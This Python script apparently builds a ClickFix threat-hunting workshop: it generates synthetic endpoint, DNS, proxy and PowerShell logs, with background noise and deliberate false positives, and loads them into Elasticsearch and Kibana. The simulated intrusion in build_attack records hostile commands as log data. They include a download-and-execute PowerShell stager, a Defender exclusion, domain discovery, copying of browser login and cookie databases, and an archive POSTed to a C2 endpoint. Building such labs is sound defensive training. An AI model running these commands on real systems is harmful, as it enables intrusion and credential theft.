#!/usr/bin/env python3
"""ClickFix workshop: build the scenario and load it into Elasticsearch.

Runs inside the generator container. Events live only in memory and are
posted straight to Elasticsearch; nothing is written to disk, and only counts
are printed.
"""
import base64
import json
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone

from lab_common import *  # noqa: F401,F403  (tokens, hosts, event builders)

AUTH = ({"Authorization": "Basic " + base64.b64encode(f"{ES_USER}:{ES_PASS}".encode()).decode()}
        if ES_PASS else {})


# ---------------------------------------------------------------------------
# The intrusion (section 3 of the guide)
# ---------------------------------------------------------------------------
def tag_file_sha256(digest):
    EVENTS[-1]["file"]["hash"] = {"sha256": digest}


def build_attack(day_procs):
    A = "attack"
    v = BY_NAME["WS-FIN-07"]
    explorer, browser = day_procs[(v["name"], T0.date())]
    home = rf"C:\Users\{v['user']}"
    temp = home + r"\AppData\Local\Temp"
    romx = temp + r"\romx"
    carrier = romx + r"\xQ7bN2wR9m.exe"

    def at(m, s=0):
        return T0 + timedelta(minutes=m, seconds=s, milliseconds=rnd.randint(0, 900))

    # T+0  drive-by article, then the ROMULUS fake-CAPTCHA lure (IP-hosted: no DNS)
    ev_dns(at(0), browser, NEWS[0], NEWS[1], A)
    ev_net(at(0, 1), browser, NEWS[1], 443, NEWS[0], A)
    ev_proxy(at(0, 1), v, "GET", f"https://{NEWS[0]}/markets/2026/rate-outlook.html", 200, 812, 145320,
             UA_CHROME, NEWS[1], A)
    ev_net(at(0, 5), browser, LURE[1], 80, None, A)
    ev_proxy(at(0, 6), v, "GET", f"http://{LURE[0]}/cf/verify.html", 200, 640, 18432, UA_CHROME, LURE[1], A)
    ev_proxy(at(0, 7), v, "GET", f"http://{LURE[0]}/cf/challenge.js", 200, 590, 6120, UA_CHROME, LURE[1], A)

    # T+0.5  paste into Win+R; Explorer starts hidden PowerShell
    ev_reg(at(0, 30), explorer, MRU, "a", CLICKFIX + "\\1", A)
    ev_reg(at(0, 30), explorer, MRU, "MRUList", "abcd", A)
    ps = proc(v, "powershell", CLICKFIX, parent=explorer)
    ev_start(at(0, 31), ps, A)

    # T+0.6  stager fetch from the ROMULUS route: URL keeps the decimal-IP form,
    #        the network layer shows the dotted address (real 1450003207 == 86.109.75.7)
    ev_net(at(0, 33), ps, ROMULUS[1], 80, None, A)
    ev_proxy(at(0, 34), v, "GET", STAGER, 200, 310, 4870, UA_PS, ROMULUS[1], A)
    ev_4104(at(0, 34), ps, f"{IWR} {STAGER} | {IEX} # {ROBOT}", A)
    ev_4104(at(0, 42), ps, STAGE2, A)

    # T+1.5  Defender exclusion for the extraction folder
    ev_5007(at(1, 30), v, r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths" + "\\" + romx + " = 0x0", A)

    # T+2  ROMULUS Route B: encrypted archive chain from orbitflownetwork.lol
    ev_dns(at(2), ps, ORBIT[0], ORBIT[1], A)
    ev_net(at(2), ps, ORBIT[1], 443, ORBIT[0], A)
    ev_proxy(at(2, 1), v, "GET", f"https://{ORBIT[0]}/dl/J8QkZUVJgV.7z", 200, 330, 943718, UA_PS, ORBIT[1], A)
    ev_file(at(2, 4), ps, temp + r"\J8QkZUVJgV.7z", 943718, A)
    tag_file_sha256("3b074d6f9bc399fbb1362aeb6ffe1e02013f10e8fa095fc2b3381d8cec270435")
    ev_dns(at(2, 6), ps, "github.com", ip_of("github.com"), A)
    ev_net(at(2, 6), ps, ip_of("github.com"), 443, "github.com", A)
    ev_proxy(at(2, 7), v, "GET", "https://github.com/ip7z/7zip/releases/download/24.08/7zr.exe", 200, 362,
             701440, UA_PS, ip_of("github.com"), A)
    ev_file(at(2, 9), ps, temp + r"\7zr.exe", 701440, A)

    # T+2.5  two passworded extractions (published passwords), then the carrier
    for i, pw in enumerate(("iQQaQ7Yo41rbZ", "RkfZvXZt6XtfuoZsHfSr")):
        arch = temp + r"\J8QkZUVJgV.7z" if i == 0 else romx + r"\CarJqRHyOtBu3mI.7z"
        z7 = proc(v, temp + r"\7zr.exe", f'"{temp}\\7zr.exe" x -p"{pw}" -y "{arch}" -o"{romx}"', parent=ps)
        ev_start(at(2, 12 + i * 4), z7, A)
    ev_file(at(2, 18), ps, romx + r"\CarJqRHyOtBu3mI.7z", 748930, A)
    tag_file_sha256("4e2955f5f5861a51c07fe386d782a3872cfe1c9e750295daa94626f2bd97d84a")
    ev_file(at(2, 19), ps, romx + r"\password.txt", 20, A)
    # the inflated carrier: 882,716,672 bytes, ~881.7 MB of .reloc padding (T1027.001)
    ev_file(at(2, 20), ps, carrier, 882716672, A)
    tag_file_sha256("1f403ac059f172e99968ce96bd0ef1bd1981070b454e3e5d75a71368c3c8762a")
    imp = proc(v, carrier, f'"{carrier}"', parent=ps, signed=False,
               sha256="1f403ac059f172e99968ce96bd0ef1bd1981070b454e3e5d75a71368c3c8762a")
    ev_start(at(2, 24), imp, A)

    # T+4..6  discovery, now children of the LegionLoader carrier
    for exe, cmd, m, s in [("whoami", "whoami /all", 4, 2), ("systeminfo", "systeminfo", 4, 20),
                           ("ipconfig", "ipconfig /all", 4, 41), ("nltest", "nltest /domain_trusts", 5, 3),
                           ("net", 'net group "Domain Admins" /domain', 5, 19), ("tasklist", "tasklist /v", 5, 37)]:
        ev_start(at(m, s), proc(v, exe, cmd, parent=imp), A)

    # T+8  browser credential stores copied to the staging folder
    local = home + r"\AppData\Local"
    stage = local + r"\Temp\x7f3a"
    sec = 0
    for tag, root in (("chr", local + r"\Google\Chrome\User Data"), ("edg", local + r"\Microsoft\Edge\User Data")):
        for src, dst in ((rf"{root}\Default\{LOGIN}", f"{tag}_ld.db"),
                         (rf"{root}\Default\Network\{COOKIES}", f"{tag}_ck.db"),
                         (rf"{root}\{LSTATE}", f"{tag}_ls.json")):
            ev_4663(at(8, sec), imp, src, A)
            ev_file(at(8, sec + 1), imp, rf"{stage}\{dst}", rnd.randint(40000, 900000), A)
            sec += 3
    ev_file(at(8, 30), imp, stage + r"\sys.txt", 18734, A)

    # T+10  37 documents copied; T+12  archive created
    for i, name in enumerate(DOCS):
        ev_file(at(10, i), imp, rf"{stage}\docs\{name}", rnd.randint(60000, 900000), A)
    zip_path = rf"{stage}\{v['name']}_{v['user']}.zip"
    ev_file(at(12), imp, zip_path, 14628544, A)

    # T+15  exfiltration to the LegionLoader results endpoint; T+16  archive deleted
    ev_dns(at(15), imp, C2[0], C2[1], A)
    ev_net(at(15, 1), imp, C2[1], 443, C2[0], A)
    ev_proxy(at(15, 9), v, "POST", f"https://{C2[0]}/nback.php", 200, 14632881, 412, UA_VIVALDI, C2[1], A)
    ev_file(at(16), imp, zip_path, None, A, delete=True)

    # T+18  persistence: Run and RunOnce keys (as documented for LegionLoader)
    ev_reg(at(18), imp, RUNKEY, "WindowsUpdateCheck", f'"{carrier}"', A)
    ev_reg(at(18, 4), imp, RUNONCE, "WindowsUpdateCheck", f'"{carrier}"', A)

    # T+20..260  LegionLoader check-ins: POST /nfront.php, published Vivaldi UA
    t, n = at(20, 15), 0
    while t < T0 + timedelta(minutes=260):
        if n % 10 == 0:
            ev_dns(t, imp, C2[0], C2[1], A)
        ev_net(jit(t, 0.2), imp, C2[1], 443, C2[0], A)
        ev_proxy(jit(t, 0.4), v, "POST", f"https://{C2[0]}/nfront.php?cid={rnd.getrandbits(32):08x}", 200,
                 rnd.randint(400, 440), rnd.randint(1060, 1140), UA_VIVALDI, C2[1], A)
        t += timedelta(seconds=60 * rnd.uniform(0.9, 1.1))
        n += 1

    # T+62  RunMRU entry deleted (anti-forensics)
    ev_reg(at(62), ps, MRU, "a", None, A, delete=True)

    # T+35  second user loads the lure but never pastes it (exposure only)
    hr = BY_NAME["WS-HR-03"]
    hb = day_procs[(hr["name"], T0.date())][1]
    ev_dns(at(35), hb, NEWS[0], NEWS[1], "exposure")
    ev_proxy(at(35, 1), hr, "GET", f"https://{NEWS[0]}/markets/2026/rate-outlook.html", 200, 790, 145320,
             UA_CHROME, NEWS[1], "exposure")
    ev_net(at(35, 4), hb, LURE[1], 80, None, "exposure")
    ev_proxy(at(35, 5), hr, "GET", f"http://{LURE[0]}/cf/verify.html", 200, 655, 18432, UA_CHROME, LURE[1], "exposure")
    ev_proxy(at(35, 6), hr, "GET", f"http://{LURE[0]}/cf/challenge.js", 200, 601, 6120, UA_CHROME, LURE[1], "exposure")


# ---------------------------------------------------------------------------
# Background noise
# ---------------------------------------------------------------------------
def workstation_day(h, day):
    u = h["user"]
    logon = datetime(day.year, day.month, day.day, 8, tzinfo=timezone.utc) + timedelta(seconds=rnd.randint(0, 1800))
    userinit = proc(h, "userinit", r"C:\Windows\system32\userinit.exe")
    explorer = proc(h, "explorer", r"C:\Windows\Explorer.EXE", parent=userinit)
    ev_start(logon, explorer)
    browser = proc(h, h["browser"], parent=explorer)
    ev_start(logon + timedelta(seconds=rnd.randint(30, 120)), browser)
    onedrive = proc(h, "onedrive", f'"{EXE["onedrive"]}" /background', parent=explorer)
    ev_start(logon + timedelta(seconds=5), onedrive, security=False)
    ev_reg(logon + timedelta(seconds=6), onedrive, RUNKEY, "OneDrive", f'"{EXE["onedrive"]}" /background')
    teams = proc(h, "teams", f'"{EXE["teams"]}" msteams:system-initiated', parent=explorer)
    ev_start(logon + timedelta(seconds=40), teams, security=False)
    for app in rnd.sample(["outlook", "excel", "winword", "notepad"], k=rnd.randint(2, 4)):
        ev_start(rand_time(day, 9, 17), proc(h, app, parent=explorer))

    for _ in range(rnd.randint(30, 50)):
        t, dom = rand_time(day), rnd.choice(COMMON)
        ip = ip_of(dom)
        ev_dns(t, browser, dom, ip)
        ev_net(jit(t, 0.3), browser, ip, 443, dom)
        if not dom.endswith(FQDN):
            ev_proxy(jit(t, 0.6), h, "GET", f"https://{dom}{rnd.choice(PATHS)}",
                     rnd.choice([200] * 12 + [304, 404]), rnd.randint(400, 1600),
                     rnd.randint(2000, 400000), ua_for(h), ip)

    t = logon
    while True:  # Teams and OneDrive chatter: periodic but very irregular
        t += timedelta(seconds=rnd.randint(300, 2400))
        if t.hour >= 18:
            break
        p, dom = rnd.choice([(teams, "teams.microsoft.com"), (onedrive, "graph.microsoft.com")])
        ev_net(t, p, ip_of(dom), 443, dom)

    if rnd.random() < 0.35:  # ordinary use of the Run dialog
        t = rand_time(day, 9, 17)
        exe, typed = rnd.choice(RUN_NORMAL)
        ev_reg(t, explorer, MRU, rnd.choice("bcdefg"), typed + "\\1")
        if exe:
            cmd = (EXE["mmc"] + r' "C:\Windows\system32\services.msc"') if exe == "mmc" else typed
            ev_start(jit(t, 0.5), proc(h, exe, cmd, parent=explorer))

    for _ in range(rnd.randint(3, 6)):
        t, roll = rand_time(day), rnd.random()
        if roll < 0.4:
            ev_file(t, browser, rf"C:\Users\{u}\Downloads\{rnd.choice(DL_NAMES)}", rnd.randint(30000, 4000000))
        elif roll < 0.7:
            ev_file(t, teams, rf"C:\Users\{u}\AppData\Local\Packages\MSTeams_8wekyb3d8bbwe\LocalCache\Microsoft\MSTeams\Logs\MSTeams_{day:%Y-%m-%d}.log")
        else:
            ev_file(t, explorer, rf"C:\Users\{u}\AppData\Roaming\Microsoft\Windows\Recent\{rnd.choice(DOC_STEMS)}.lnk")

    if rnd.random() < 0.2:  # Intune running an inventory script with -ExecutionPolicy Bypass
        t = rand_time(day)
        agent = proc(h, "agentexec", f'"{EXE["agentexec"]}" -powershell', user=None)
        script = rf"C:\Program Files (x86)\Microsoft Intune Management Extension\Policies\Scripts\{guid()[1:9].lower()}_inventory.ps1"
        intune = proc(h, "powershell", f'"{PS_PATH}" -NoProfile -executionPolicy bypass -file "{script}"',
                      parent=agent, user=None)
        ev_start(t, intune)
        ev_4104(jit(t, 2), intune, r"Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | Select-Object ProductName, DisplayVersion, CurrentBuild")
    return explorer, browser


def server_noise(h, day):
    svc = proc(h, "svchost", r"C:\Windows\system32\svchost.exe -k netsvcs -p", user=None)
    for _ in range(rnd.randint(25, 40)):
        t = rand_time(day, 0, 24)
        dom = rnd.choice(["settings-win.data.microsoft.com", "ctldl.windowsupdate.com",
                          "time.windows.com", "fe2.update.microsoft.com"])
        ev_dns(t, svc, dom, ip_of(dom))
        ev_net(jit(t, 0.3), svc, ip_of(dom), 443, dom)
    if h["name"] == "SRV-SQL-01":
        agent = proc(h, "sqlagent", f'"{EXE["sqlagent"]}" -i MSSQLSERVER')
        for hour in (1, 13):
            t = datetime(day.year, day.month, day.day, hour, tzinfo=timezone.utc) + timedelta(seconds=rnd.randint(0, 60))
            ev_start(t, proc(h, "sqlcmd", 'SQLCMD.EXE -S localhost -E -Q "EXEC dbo.usp_NightlyBackup"', parent=agent))
            ev_file(t + timedelta(minutes=4), agent, rf"D:\SQLBackup\FinanceDB_{day:%Y%m%d}_{hour:02d}00.bak",
                    rnd.randint(800_000_000, 900_000_000))
    else:
        system = proc(h, "system", "System", user=None)
        clients = [x for x in HOSTS if not x["server"]]
        for _ in range(rnd.randint(40, 60)):
            ev_net_in(rand_time(day), system, rnd.choice(clients)["ip"], 445)


def build_noise():
    days = [(T0 + timedelta(days=d)).date() for d in range(-2, 3)]
    day_procs = {}
    for h in HOSTS:
        for day in days:
            if h["server"]:
                server_noise(h, day)
            else:
                day_procs[(h["name"], day)] = workstation_day(h, day)
        if not h["server"]:
            gu = proc(h, "googleupdate", f'"{EXE["googleupdate"]}" /c', user=None)
            ev_4698(rand_time(rnd.choice(days[:-1])), gu, r"\GoogleUpdateTaskMachineUA",
                    EXE["googleupdate"], "/ua /installsource scheduler", "PT1H")
    return days, day_procs


# ---------------------------------------------------------------------------
# Deliberate false positives
# ---------------------------------------------------------------------------
def build_false_positives(days, day_procs):
    FP = "false_positive"
    it = BY_NAME["WS-IT-01"]
    for day in days:  # admin installs tools from the internal repo
        explorer = day_procs[(it["name"], day)][0]
        for _ in range(rnd.randint(2, 3)):
            t = rand_time(day, 9, 17)
            p = proc(it, "powershell", f'"{PS_PATH}"', parent=explorer)
            ev_start(t, p)
            ev_dns(t + timedelta(seconds=20), p, REPO[0], REPO[1])
            ev_net(t + timedelta(seconds=21), p, REPO[1], 443, REPO[0])
            ev_4104(t + timedelta(seconds=22), p,
                    f'{IWR_FULL} -Uri "https://{REPO[0]}/tools/Install-Agent.ps1" -OutFile "$env:TEMP\\Install-Agent.ps1"; '
                    f'& "$env:TEMP\\Install-Agent.ps1" -Server srv-mgmt01')

    # hardest false positive: the admin pastes an internal one-liner into Win+R
    day = days[1]
    t = rand_time(day, 10, 11)
    explorer = day_procs[(it["name"], day)][0]
    cmd = f'{PS} -nop -c "{IWR} https://{REPO[0]}/tools/inventory.ps1 | {IEX}"'
    ev_reg(t, explorer, MRU, "a", cmd + "\\1", FP)
    p = proc(it, "powershell", cmd, parent=explorer)
    ev_start(t + timedelta(seconds=1), p, FP)
    ev_dns(t + timedelta(seconds=2), p, REPO[0], REPO[1], FP)
    ev_net(t + timedelta(seconds=2), p, REPO[1], 443, REPO[0], FP)
    ev_4104(t + timedelta(seconds=3), p, f"{IWR} https://{REPO[0]}/tools/inventory.ps1 | {IEX}", FP)
    ev_4104(t + timedelta(seconds=4), p, r"Get-CimInstance Win32_ComputerSystem | Select-Object Name, Model | ConvertTo-Json | Out-File \\fileserver01\it$\inventory\$env:COMPUTERNAME.json", FP)

    # developer uploads a large archive to the sanctioned SaaS through the browser
    dev = BY_NAME["WS-DEV-12"]
    day = days[1]
    t = rand_time(day, 14, 15)
    explorer, browser = day_procs[(dev["name"], day)]
    zipper = proc(dev, "7zfm", parent=explorer)
    ev_start(t, zipper, FP)
    ev_file(t + timedelta(seconds=40), zipper, r"C:\Users\adev\Downloads\build-artifacts-2026.zip", 22814331, FP)
    ev_dns(t + timedelta(seconds=90), browser, SAAS[0], SAAS[1], FP)
    ev_net(t + timedelta(seconds=90), browser, SAAS[1], 443, SAAS[0], FP)
    ev_proxy(t + timedelta(seconds=118), dev, "POST", f"https://{SAAS[0]}/upload", 200, 22871904, 980,
             ua_for(dev), SAAS[1], FP)

    # GPO-driven Defender exclusion on the SQL server
    d0 = days[0]
    ev_5007(datetime(d0.year, d0.month, d0.day, 7, 15, tzinfo=timezone.utc), BY_NAME["SRV-SQL-01"],
            r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths\D:\SQLData = 0x0", FP)


# ---------------------------------------------------------------------------
# Elasticsearch and Kibana
# ---------------------------------------------------------------------------
MAPPING = {
    "settings": {"number_of_shards": 1, "number_of_replicas": 0},
    "mappings": {
        "dynamic_templates": [
            {"event_data": {"path_match": "winlog.event_data.*", "mapping": {"type": "wildcard"}}},
            {"strings": {"match_mapping_type": "string", "mapping": {"type": "keyword", "ignore_above": 8191}}},
        ],
        "properties": {
            "@timestamp": {"type": "date"},
            "message": {"type": "text"},
            "host": {"properties": {"ip": {"type": "ip"}}},
            "source": {"properties": {"ip": {"type": "ip"}, "port": {"type": "long"}, "bytes": {"type": "long"}}},
            "destination": {"properties": {"ip": {"type": "ip"}, "port": {"type": "long"}, "bytes": {"type": "long"}}},
            "dns": {"properties": {"resolved_ip": {"type": "ip"}}},
            "file": {"properties": {"size": {"type": "long"}, "path": {"type": "wildcard"}}},
            "process": {"properties": {
                "pid": {"type": "long"}, "command_line": {"type": "wildcard"}, "executable": {"type": "wildcard"},
                "parent": {"properties": {"pid": {"type": "long"}, "command_line": {"type": "wildcard"},
                                          "executable": {"type": "wildcard"}}}}},
            "registry": {"properties": {"path": {"type": "wildcard"},
                                        "data": {"properties": {"strings": {"type": "wildcard"}}}}},
            "powershell": {"properties": {"file": {"properties": {"script_block_text": {"type": "wildcard"}}}}},
            "url": {"properties": {"full": {"type": "wildcard"}}},
            "http": {"properties": {"request": {"properties": {"bytes": {"type": "long"}}},
                                    "response": {"properties": {"bytes": {"type": "long"},
                                                                "status_code": {"type": "long"}}}}},
            "winlog": {"properties": {"event_id": {"type": "long"}}},
        },
    },
}


def http(method, url, body=None, ctype="application/json", headers=None, ok404=False):
    if body is not None and not isinstance(body, bytes):
        body = json.dumps(body).encode()
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"Content-Type": ctype, **AUTH, **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=120) as resp:
            raw = resp.read()
            return json.loads(raw) if raw else {}
    except urllib.error.HTTPError as err:
        if ok404 and err.code == 404:
            return {}
        raise RuntimeError(f"{method} {url} -> {err.code}: {err.read().decode()[:400]}")


def load():
    http("DELETE", f"{ES_URL}/{INDEX}", ok404=True)
    http("PUT", f"{ES_URL}/{INDEX}", MAPPING)
    for i in range(0, len(EVENTS), 2000):
        chunk = EVENTS[i:i + 2000]
        body = "".join('{"index":{}}\n' + json.dumps(e, ensure_ascii=False) + "\n" for e in chunk)
        res = http("POST", f"{ES_URL}/{INDEX}/_bulk", body.encode("utf-8"), "application/x-ndjson")
        if res.get("errors"):
            bad = next(item["index"] for item in res["items"] if "error" in item["index"])
            raise RuntimeError(f"bulk indexing failed: {json.dumps(bad)[:600]}")
        print(f"  indexed {i + len(chunk)}/{len(EVENTS)}")
    http("POST", f"{ES_URL}/{INDEX}/_refresh")
    print("documents in index:", http("GET", f"{ES_URL}/{INDEX}/_count")["count"])


def data_view():
    body = {"data_view": {"id": INDEX, "title": INDEX, "name": "BsidesLab",
                          "timeFieldName": "@timestamp"}, "override": True}
    last = None
    for _ in range(30):
        try:
            http("POST", f"{KIBANA_URL}/api/data_views/data_view", body, headers={"kbn-xsrf": "true"})
            print(f"Kibana data view 'BsidesLab' ({INDEX}) is ready")
            return
        except Exception as exc:  # Kibana may still be starting
            last = exc
            time.sleep(10)
    print(f"Could not create the data view ({last}); create it by hand (section 7).")


def main():
    print(f"ClickFix lab generator  seed={SEED}  T0={iso(T0)}")
    days, day_procs = build_noise()
    build_attack(day_procs)
    build_false_positives(days, day_procs)
    cutoff = iso(NOW)
    EVENTS[:] = sorted((e for e in EVENTS if e["@timestamp"] <= cutoff), key=lambda e: e["@timestamp"])
    counts = {}
    for e in EVENTS:
        counts[e["event"]["module"]] = counts.get(e["event"]["module"], 0) + 1
    print(f"built {len(EVENTS)} events: {counts}")
    if DRY_RUN:
        print("DRY_RUN=1: nothing sent")
        return
    load()
    data_view()
    print("Done. Open Kibana > Discover, pick the BsidesLab data view, set the time range to the last 7 days.")


if __name__ == "__main__":
    main()
